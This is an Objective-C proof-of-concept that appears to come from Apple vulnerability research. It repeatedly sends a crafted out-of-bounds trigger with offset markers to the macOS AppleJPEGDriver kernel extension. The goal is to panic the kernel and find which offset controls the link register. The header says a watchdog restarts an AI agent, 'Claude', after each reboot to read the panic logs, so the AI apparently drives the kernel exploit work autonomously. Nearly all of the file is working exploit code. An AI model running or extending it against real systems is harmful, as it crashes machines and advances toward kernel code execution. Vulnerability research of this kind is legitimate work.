/*
 * v047_lr_hunt.m — Standalone V-047 offset marker crash loop
 *
 * No kext dependency. Sends V-047 OOB trigger with offset markers
 * (0xDEAD00XX41414141) repeatedly. On most runs PGZ catches the
 * OOB → panic → reboot. On some runs the overflow hits a kernel
 * stack frame instead → stack protector panic with our marker in lr.
 *
 * The watchdog restarts Claude after each reboot. Claude checks the
 * panic log for lr containing 0xDEAD → identifies the controlling offset.
 *
 * Build:
 *   clang -framework Foundation -framework IOKit -O2 -fobjc-arc \
 *         -o v047_lr_hunt v047_lr_hunt.m
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>

int main() {
    printf("=== V-047 LR Hunt — Standalone Crash Loop ===\n");
    printf("PID=%d UID=%d\n", getpid(), getuid());
    printf("Looking for stack corruption with offset markers\n\n");

    int logfd = open("/Users/dmaynor/code/apple-vuln-research/.tmp/v047-lr-hunt.log",
                     O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (logfd >= 0) {
        char line[128];
        int len = snprintf(line, sizeof(line), "=== Run at boot session, PID=%d ===\n", getpid());
        write(logfd, line, len);
        fcntl(logfd, F_FULLFSYNC);
    }

    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { printf("AppleJPEGDriver not found\n"); return 1; }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr) { printf("Open failed: 0x%x\n", kr); return 1; }
    printf("[+] AppleJPEGDriver opened\n");

    uint8_t input[4096], output[4096];
    memset(input, 0, sizeof(input));

    /* Validation fields */
    *(uint32_t *)(input + 0x04) = 0x200;
    *(uint32_t *)(input + 0x0c) = 0x10;
    *(uint32_t *)(input + 0x14) = 0x40;
    *(uint32_t *)(input + 0x18) = 0x40;
    *(uint64_t *)(input + 0x30) = 1;

    /* Offset markers in data region */
    for (int off = 0x5C; off < 4096; off += 8) {
        uint64_t marker = 0xDEAD000000000000ULL |
                          ((uint64_t)((off - 0x5C) / 8) << 32) |
                          0x41414141ULL;
        *(uint64_t *)(input + off) = marker;
    }

    /* Fire 200 OOB triggers — enough to crash most heap layouts */
    printf("[*] Sending 200 OOB triggers with offset markers...\n");
    for (int i = 0; i < 200; i++) {
        size_t outsz = sizeof(output);
        kr = IOConnectCallStructMethod(conn, 5, input, sizeof(input),
                                       output, &outsz);
        if (i < 3 || i % 50 == 0)
            printf("  [%d] 0x%08x\n", i, kr);
    }

    printf("[*] 200 triggers sent. Waiting for delayed panic...\n");

    if (logfd >= 0) {
        char line[64];
        int len = snprintf(line, sizeof(line), "200 triggers sent, waiting\n");
        write(logfd, line, len);
        fcntl(logfd, F_FULLFSYNC);
        close(logfd);
    }

    /* Wait for setPowerState timeout panic */
    for (int i = 0; i < 30; i++) {
        sleep(1);
        if (i % 10 == 0) printf("  %ds...\n", i);
    }

    printf("[*] No panic in 30s. Exiting.\n");
    IOServiceClose(conn);
    return 0;
}
